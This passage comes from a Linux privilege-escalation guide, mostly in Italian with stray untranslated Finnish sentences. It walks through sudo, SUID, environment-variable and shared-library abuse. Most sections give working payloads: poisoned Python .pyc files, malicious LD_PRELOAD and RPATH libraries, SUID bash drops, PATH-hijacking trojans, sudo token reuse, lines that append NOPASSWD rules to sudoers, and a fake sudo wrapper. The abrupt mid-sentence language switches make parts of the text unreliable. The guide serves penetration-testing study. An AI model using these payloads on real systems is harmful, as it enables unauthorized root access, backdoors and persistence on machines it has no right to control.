python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Procedura di sfruttamento:

1. Esegui una volta lo script consentito da sudo, così Python crea il file legittimo nella cache, se non esiste già.
2. Leggi i primi 16 byte del file `.pyc` legittimo e riutilizzali nel file avvelenato.
3. Compila un oggetto codice con il payload, applicagli `marshal.dumps(...)`, elimina il file originale della cache e ricrealo usando l’intestazione originale seguita dal tuo bytecode malevolo.
4. Riesegui lo script consentito con sudo affinché l'import esegua il tuo payload come root.

Note importanti:

- Riutilizzare l'intestazione originale è fondamentale perché Python confronta i metadati della cache con il file sorgente, non verifica se il contenuto del bytecode corrisponde davvero al sorgente.
- È particolarmente utile quando il file sorgente appartiene a root e non è scrivibile, ma la directory `__pycache__` che lo contiene lo è.
- `PYTHONDONTWRITEBYTECODE=1` e `python -B` impediscono a Python di scrivere nuovi file `.pyc`; **non** gli impediscono di caricare una cache già valida e sostituita da un attaccante. Il confine critico è la possibilità per un utente con privilegi inferiori di sostituire una cache che l'import con privilegi elevati accetterà. Prima di caricare il bytecode memorizzato nella cache, Python verifica i metadati di timestamp/dimensione oppure l'hash. Consulta il [riferimento sull'import di Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) e la [documentazione della riga di comando](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Struttura minima della prova di concetto:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Assicurati che nessuna directory nel percorso di import di Python con privilegi elevati sia scrivibile da utenti con privilegi inferiori, inclusa `__pycache__`.
- Verifica la proprietà e i permessi delle directory della cache, inclusi i file `.pyc` esistenti. Disabilitare la scrittura del bytecode può ridurre la creazione di nuove cache, ma non neutralizza una cache esistente che può essere sostituita.
- Tratta i moduli Python locali e le directory della cache scrivibili come tratteresti gli script di shell o le librerie condivise scrivibili eseguiti da root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV mantenuta tramite sudo env_keep → shell root

Se sudoers mantiene `BASH_ENV` (ad es. `Defaults env_keep+="ENV BASH_ENV"`), puoi sfruttare il comportamento di avvio non interattivo di Bash per eseguire codice arbitrario come root quando invochi un comando consentito.<sup>[[24]](#references)</sup>

- Perché funziona: nelle shell non interattive, Bash valuta `$BASH_ENV` e carica quel file prima di eseguire lo script di destinazione. Molte regole sudo consentono di eseguire uno script o un wrapper di shell. Se sudo mantiene `BASH_ENV`, il tuo file viene caricato con i privilegi di root.<sup>[[23]](#references)</sup>

- Requirements:
  - Una regola sudo eseguibile (qualsiasi destinazione che avvia `/bin/bash` in modalità non interattiva o qualsiasi script Bash).
  - `BASH_ENV` presente in `env_keep` (verifica con `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Rimuovi `BASH_ENV` (e `ENV`) da `env_keep`; preferisci `env_reset`.
  - Evita i wrapper di shell per i comandi consentiti con sudo; usa binari essenziali.
  - Valuta la registrazione I/O di sudo e gli avvisi quando vengono usate variabili d'ambiente mantenute.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform tramite sudo con HOME mantenuta (!env_reset)

Quando sudo consente di eseguire Terraform come utente con privilegi superiori, `!env_reset` è un indizio che invita a verificare quali variabili d'ambiente sopravvivono effettivamente a quella specifica regola. Verifica il valore effettivo di `HOME` o `TF_CLI_CONFIG_FILE` prima di considerare attiva la configurazione CLI `.terraformrc` o `terraform.rc` scrivibile dal chiamante. Una voce `provider_installation.dev_overrides` è rilevante solo se il comando Terraform specificato carica quel provider e il chiamante può collocare il suo eseguibile nella directory selezionata.<sup>[[25]](#references)</sup>

- Punta il provider richiesto a una directory scrivibile e inserisci un plugin malevolo con il nome del provider (ad es., `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform non supera l’handshake del plugin Go, ma esegue il payload come root prima di terminare, lasciando una shell SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Override di TF_VAR + aggiramento della convalida dei symlink

Le variabili Terraform possono essere fornite tramite variabili d’ambiente `TF_VAR_<name>` se la specifica regola sudo le mantiene. Una **lettura** tramite symlink di origine richiede anche un provider che segua il link e copi il risultato protetto in una destinazione leggibile dal chiamante. Una **scrittura** tramite symlink di destinazione richiede separatamente una voce di destinazione controllata dal chiamante e un provider privilegiato che la segua durante la scrittura; un job pianificato successivo è solo una delle possibili conseguenze. Prima di provare uno dei due percorsi, esamina la concessione sudo esatta, i file `.tf` pertinenti, la configurazione CLI selezionata e la proprietà dei percorsi con comandi di sola lettura come `sudo -l`, `stat` e `readlink`. Le convalide lessicali deboli come `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` non risolvono i symlink:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform risolve il symlink e copia il vero `/root/root.txt` in una destinazione leggibile dall’attaccante. Lo stesso approccio può essere usato per **scrivere** in percorsi privilegiati creando in anticipo symlink di destinazione (ad es., facendo puntare il percorso di destinazione del provider all’interno di `/etc/cron.d/`).

### requiretty / !requiretty

Su alcune distribuzioni meno recenti, sudo può essere configurato con `requiretty`, che impone l’esecuzione di sudo solo da un TTY interattivo. Se è impostato `!requiretty` (o l’opzione è assente), sudo può essere eseguito da contesti non interattivi, come shell inversi, job cron o script.

```bash
Defaults !requiretty
```

Non si tratta di una vulnerabilità diretta di per sé, ma amplia le situazioni in cui è possibile abusare delle regole sudo senza bisogno di un PTY completo.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path non sicuro → dirottamento del PATH

Se `sudo -l` mostra `env_keep+=PATH` oppure un `secure_path` che contiene voci scrivibili dall’attaccante (ad es., `/home/<user>/bin`), un comando esterno senza percorso esplicito all’interno dell’obiettivo consentito da sudo può essere sostituito.<sup>[[3]](#references)</sup> Anche l’assenza di un `secure_path` effettivo merita di essere verificata **se** l’ambiente sudo del comando mantiene un `PATH` controllato dal chiamante; la sola assenza non dimostra che sia così. Leggi lo script autorizzato senza eseguirlo, quindi verifica l’esatta regola RunAs e degli argomenti, il percorso di ricerca dei comandi effettivo e una directory precedente, scrivibile e attraversabile, contenente il nome del comando. L’autenticazione, `NOEXEC`, i comandi interni della shell e i percorsi assoluti dei comandi possono cambiare l’esito.

- Requisiti: una regola sudo (spesso `NOPASSWD`) che esegue uno script o un binario che invoca comandi senza percorsi assoluti (`free`, `df`, `ps` ecc.) e una voce PATH scrivibile che viene cercata per prima.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Esecuzione di sudo che aggira i percorsi
**Passa** ad altri file da leggere o usa **symlink**. Ad esempio, nel file sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Se si usa un **carattere jolly** (\*), è ancora più facile:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Contromisure**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Comando sudo/binario SUID senza percorso del comando

Jos **sudo-käyttöoikeus** annetaan yksittäiselle komennolle **määrittämättä polkua**: _hacker10 ALL= (root) less_ , sitä voi hyödyntää muuttamalla PATH-muuttujaa.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Questa tecnica può essere usata anche se un binario **SUID** **esegue un altro comando senza specificarne il percorso (controlla sempre con** _**strings**_ **il contenuto di un binario SUID sospetto)**.

[Hyötykuormaesimerkkejä suoritettavaksi.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>SUID-binääritiedosto, jossa on komennon polku

Se il binario **SUID** **esegue un altro comando specificandone il percorso**, puoi provare a **esportare una funzione** con il nome del comando richiamato dal file SUID.

Jos esimerkiksi suid-binääritiedosto kutsuu komentoa _**/usr/sbin/service apache2 start**_ , kokeile luoda funktio ja viedä se ympäristöön:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Kun sitten kutsut suid-binääritiedostoa, tämä funktio suoritetaan.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Mukautetut SUID-kopiointikääreet

Pääkäyttäjän omistama SUID-apuohjelma, joka hyväksyy lähde- ja kohdepolut, voi ylittää kaksi erilaista luottamusrajaa. Se costruisce un comando shell a partire da uno dei due argomenti (ad esempio, passando un comando `cp` costruito a `system()`), i metacaratteri della shell potrebbero consentire di eseguire un altro comando con i privilegi effettivi. Vaikka se kutsuisi `cp`-komentoa turvallisesti ilman komentotulkkia, rajoittamaton kohdepolku voi sallia mielivaltaisen kirjoittamisen pääkäyttäjän oikeuksin esimerkiksi tiedostoon `/etc/passwd`. Esamina la gestione degli argomenti del wrapper, il comportamento dell'UID effettivo, le restrizioni sulla destinazione e se il file copiato conserva contenuti controllati dal chiamante; un errore generico di `cp` o il solo bit SUID non dimostrano nessuno dei due percorsi. Luettele binääritiedosto ja käyttöoikeudet passiivisesti ennen manuaalista testausta.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUID-kääreen suorittama kirjoitettavissa oleva skripti

Una configurazione errata comune nelle applicazioni personalizzate è un wrapper binario SUID di proprietà di root che esegue uno script, mentre lo script stesso è scrivibile da utenti con pochi privilegi.

Tyypillinen malli:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Jos tiedosto `/usr/local/bin/backup.sh` on kirjoitettavissa, voit lisätä siihen hyötykuorman komentoja ja suorittaa sitten SUID-kääreen:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Controlli rapidi:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Tämä hyökkäysreitti on erityisen yleinen hakemistoon `/usr/local/bin` asennetuissa ”ylläpito”-/”varmuuskopiointi”-kääreissä.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD ja **LD_LIBRARY_PATH**

La variabile d'ambiente **LD_PRELOAD** serve a specificare una o più librerie condivise (file .so) da caricare da parte del loader prima di tutte le altre, inclusa la libreria C standard (`libc.so`). Questo processo è noto come precaricamento di una libreria.

Järjestelmän turvallisuuden ylläpitämiseksi ja tämän ominaisuuden väärinkäytön estämiseksi, erityisesti **suid/sgid** -suoritettavien tiedostojen kohdalla, järjestelmä kuitenkin asettaa tiettyjä ehtoja:

- Lataaja sivuuttaa **LD_PRELOAD** -muuttujan sellaisten suoritettavien tiedostojen kohdalla, joissa todellinen käyttäjätunnus (_ruid_) ei vastaa tehokasta käyttäjätunnusta (_euid_).
- Suid/sgid-suoritettavien tiedostojen kohdalla esiladataan vain vakiopoluissa sijaitsevat kirjastot, joilla on myös suid/sgid-bitti.

L'escalatione dei privilegi può verificarsi se si ha la possibilità di eseguire comandi con `sudo` e l'output di `sudo -l` include l'istruzione **env_keep+=LD_PRELOAD**. Questa configurazione consente alla variabile d'ambiente **LD_PRELOAD** di persistere e di essere riconosciuta anche quando i comandi vengono eseguiti con `sudo`, il che può portare all'esecuzione di codice arbitrario con privilegi elevati.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Salvare come **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Quindi **compilarlo** usando:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Infine, **escalare i privilegi** eseguendo

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Un'escalation dei privilegi simile può essere sfruttata se l'attaccante controlla la variabile d'ambiente **LD_LIBRARY_PATH** , poiché controlla il percorso in cui verranno cercate le librerie.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Binario SUID – iniezione di .so

Quando ci si imbatte in un binario con permessi **SUID** che sembra insolito, è buona norma verificare se carica correttamente i file **.so** . È possibile verificarlo eseguendo il comando seguente:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Ad esempio, un errore come _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ suggerisce una potenziale possibilità di sfruttamento.

Per sfruttare questa situazione, si può creare un file C, ad esempio _"/path/to/.config/libcalc.c"_, contenente il codice seguente:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Una volta compilato ed eseguito, questo codice mira a elevare i privilegi modificando i permessi dei file ed eseguendo una shell con privilegi elevati.

Compilare il file C precedente in un file oggetto condiviso (.so) con:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Infine, eseguendo il binario SUID interessato si dovrebbe attivare l'exploit, con il rischio di compromettere il sistema.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Hijacking di oggetti condivisi

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Ora che abbiamo trovato un binario SUID che carica una libreria da una cartella in cui possiamo scrivere, creiamo in quella cartella la libreria con il nome necessario:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Se si ottiene un errore come

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

significa che la libreria generata deve avere una funzione chiamata `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) è un elenco selezionato di binari Unix che un aggressore può sfruttare per aggirare le restrizioni di sicurezza locali. [**GTFOArgs**](https://gtfoargs.github.io/) è lo stesso, ma per i casi in cui è possibile **iniettare solo argomenti** in un comando.

Il progetto raccoglie funzioni legittime dei binari Unix che possono essere sfruttate per uscire da shell con restrizioni, elevare o mantenere privilegi elevati, trasferire file, avviare shell bind e reverse e svolgere altre attività successive allo sfruttamento.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Se è possibile accedere a `sudo -l`, si può usare lo strumento [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) per verificare se individua un modo per sfruttare una qualsiasi regola di sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Riutilizzo dei token di sudo

Se si dispone di **accesso a sudo** ma non della password, è possibile elevare i privilegi **attendendo l'esecuzione di un comando sudo e poi dirottando il token di sessione**.<sup>[[18]](#references)</sup>

Requisiti per l'escalation dei privilegi:

- Hai già una shell come utente "_sampleuser_"
- "_sampleuser_" ha **usato `sudo`** per eseguire qualcosa negli **ultimi 15 minuti** (per impostazione predefinita, questa è la durata del token sudo che ci consente di usare `sudo` senza inserire password)
- `cat /proc/sys/kernel/yama/ptrace_scope` restituisce 0
- `gdb` è accessibile (è possibile caricarlo)

(Puoi abilitare temporaneamente `ptrace_scope` con `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` oppure modificarlo in modo permanente intervenendo su `/etc/sysctl.d/10-ptrace.conf` e impostando `kernel.yama.ptrace_scope = 0`)

Se tutti questi requisiti sono soddisfatti, **puoi effettuare l'escalation dei privilegi usando:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Il **primo exploit** (`exploit.sh`) creerà il file binario `activate_sudo_token` in _/tmp_. Puoi usarlo per **attivare il token sudo nella tua sessione** (non otterrai automaticamente una shell root; esegui `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Il **secondo exploit** (`exploit_v2.sh`) creerà una shell sh in _/tmp_ **di proprietà di root e con setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- Il **terzo exploit** (`exploit_v3.sh`) **creerà un file sudoers** che rende **eterni i token sudo e consente a tutti gli utenti di usare sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Nomeutente>

Se hai **permessi di scrittura** nella cartella o su uno qualsiasi dei file creati al suo interno, puoi usare il binario [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) per **creare un token sudo per un utente e un PID**.\
Ad esempio, se puoi sovrascrivere il file _/var/run/sudo/ts/sampleuser_ e hai una shell come quell'utente con PID 1234, puoi **ottenere privilegi sudo** senza dover conoscere la password, eseguendo:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Il file `/etc/sudoers` e i file contenuti in `/etc/sudoers.d` configurano chi può usare `sudo` e in che modo. Questi file, **per impostazione predefinita, possono essere letti solo dall'utente root e dal gruppo root**.\
**Se** puoi **leggere** questo file, potresti **ottenere informazioni interessanti**; se invece puoi **scrivere** su un qualsiasi file, potrai **effettuare l'escalation dei privilegi**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Se puoi scrivere, puoi abusare di questo permesso

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Un altro modo per abusare di questi permessi:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Esistono alcune alternative al binario `sudo`, come `doas` per OpenBSD. Ricordati di controllarne la configurazione in `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Se `doas` consente l'uso di un editor o interprete, verifica le vie di fuga in stile GTFOBins:

```bash
doas vim
:!/bin/sh
```

Anche una regola di `doas` che consente l'esecuzione come root della versione originale di `dstat`, basata su Python, merita di essere esaminata per verificare il percorso dei plugin. Il suo [manuale](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) e il [codice sorgente](https://github.com/dstat-real/dstat/blob/master/dstat) indicano `/usr/share/dstat/` e `/usr/local/share/dstat/` tra i percorsi dei plug-in `dstat_*.py`. Se l'utente corrente può scrivere in un percorso effettivamente utilizzato dalla build installata e cercarvi file, un plug-in selezionato potrebbe essere eseguito con l'identità RunAs di `doas`. Verifica la regola effettiva, il meccanismo di ricerca dei plug-in di quella build, i permessi o le ACL della directory e delle directory superiori, e se il chiamante può selezionare un plug-in; una regola per `dstat` o una directory scrivibile, da sola, è solo un indizio. Altre implementazioni di `dstat` possono utilizzare sistemi di plug-in diversi. Esamina i metadati passivamente, senza caricare un plug-in.

### Sudo-Hijacking

Se sai che un **utente di solito si connette a una macchina e usa `sudo`** per elevare i privilegi e hai ottenuto una shell nel contesto di quell'utente, puoi **creare un nuovo eseguibile sudo** che eseguirà il tuo codice come root e poi il comando dell'utente. Quindi, **modifica il $PATH** del contesto utente (ad esempio aggiungendo il nuovo percorso a .bash_profile), in modo che quando l'utente esegue sudo venga eseguito il tuo eseguibile sudo.

Nota che, se l'utente utilizza una shell diversa (non bash), dovrai modificare altri file per aggiungere il nuovo percorso. Ad esempio, [ sudo-piggyback](https://github.com/APTy/sudo-piggyback) modifica `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Puoi trovare un altro esempio in [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Oppure eseguendo qualcosa come:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Librerie condivise

### ld.so

Il file `/etc/ld.so.conf` indica **da dove provengono i file di configurazione caricati**. In genere, questo file contiene il seguente percorso: `include /etc/ld.so.conf.d/*.conf`

Ciò significa che verranno letti i file di configurazione di `/etc/ld.so.conf.d/*.conf`. Questi file di configurazione **indicano altre cartelle** in cui le **librerie** verranno **cercate** . Ad esempio, il contenuto di `/etc/ld.so.conf.d/libc.conf` è `/usr/local/lib`. **Ciò significa che il sistema cercherà le librerie in `/usr/local/lib`**.

Se per qualche motivo **un utente dispone dei permessi di scrittura** su uno qualsiasi dei percorsi indicati: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, qualsiasi file all'interno di `/etc/ld.so.conf.d/` o qualsiasi cartella indicata nel file di configurazione contenuto in `/etc/ld.so.conf.d/*.conf`, potrebbe riuscire a elevare i propri privilegi.\
Scopri **come sfruttare questa configurazione errata** nella pagina seguente:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Copiando la libreria in `/var/tmp/flag15/`, il programma la utilizzerà da questo percorso, come specificato nella variabile `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Poi crea una libreria malevola in `/var/tmp` con `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Funzionalità

Le capability di Linux forniscono **a un processo un sottoinsieme dei privilegi root disponibili**. Questo di fatto suddivide i **privilegi di root in unità più piccole e distinte**. Ciascuna di queste unità può quindi essere concessa in modo indipendente ai processi. In questo modo si riduce l'insieme completo dei privilegi, diminuendo i rischi di sfruttamento.\
Leggi la pagina seguente per **scoprire di più sulle capability e su come abusarne**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Permessi delle directory

In una directory, il **bit "esecuzione"** indica che l'utente interessato può eseguire "**cd**" per accedere alla cartella.\
Il bit **"lettura"** indica che l'utente può **elencare** i **file**, mentre il bit **"scrittura"** indica che l'utente può **eliminare** e **creare** nuovi **file**.

## <span class="translation-source-anchor" id="acls"></span>ACL

Le liste di controllo degli accessi (ACL) costituiscono un livello secondario di permessi discrezionali, in grado di **scavalcare i tradizionali permessi ugo/rwx**. Questi permessi migliorano il controllo sull'accesso a file o directory, consentendo o negando i diritti a utenti specifici che non ne sono proprietari e non fanno parte del gruppo. Questo livello di **granularità garantisce una gestione degli accessi più precisa**. Ulteriori dettagli sono disponibili [**qui**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Concedi** all'utente "kali" i permessi di lettura e scrittura su un file:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Recupera** dal sistema i file con ACL specifiche:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Backdoor ACL nascosta nei file di configurazione aggiuntivi di sudoers

Un errore di configurazione comune consiste in un file di proprietà di root in `/etc/sudoers.d/` con modalità `440` che concede comunque l'accesso in scrittura a un utente con privilegi bassi tramite ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Se trovi qualcosa come `user:alice:rw-`, l'utente può aggiungere una regola sudo nonostante i bit di modalità restrittivi:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Si tratta di un vettore di persistenza/escalation dei privilegi tramite ACL ad alto impatto, perché è facile non notarlo nelle verifiche basate solo su `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Sessioni shell aperte

L'accesso a GNU Screen tra utenti diversi dipende dalla **configurazione e dall'ACL della sessione in esecuzione**, non solo dalla versione. [La documentazione di GNU Screen](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) specifica che il programma deve essere compilato con il supporto multiutente; `multiuser on` e una concessione `acladd` o `aclchg` appropriata consentono a un altro utente di collegarsi. [Il manuale richiede anche setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) per individuare le sessioni di altri utenti. La presenza di un socket visibile di proprietà di root o di un eseguibile `screen` SUID, da sola, non dimostra che sia possibile collegarsi a una shell di root. Prima di considerarlo un vettore di escalation, verifica che la sessione attiva sia multiutente, che l'utente corrente disponga effettivamente dei permessi di input/esecuzione dei comandi e che la shell nella sessione sia eseguita come l'utente proprietario con privilegi elevati.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>dirottamento delle sessioni screen

**Elencare le sessioni screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![dirottamento delle sessioni screen - Percorsi dei socket (alcuni sistemi espongono uno come collegamento simbolico dell’altro): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Collegarsi a una sessione**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>dirottamento delle sessioni tmux

Questo era un problema delle **vecchie versioni di tmux**. Non sono riuscito a dirottare una sessione tmux (v2.1) creata da root come utente non privilegiato.

**Elencare le sessioni tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

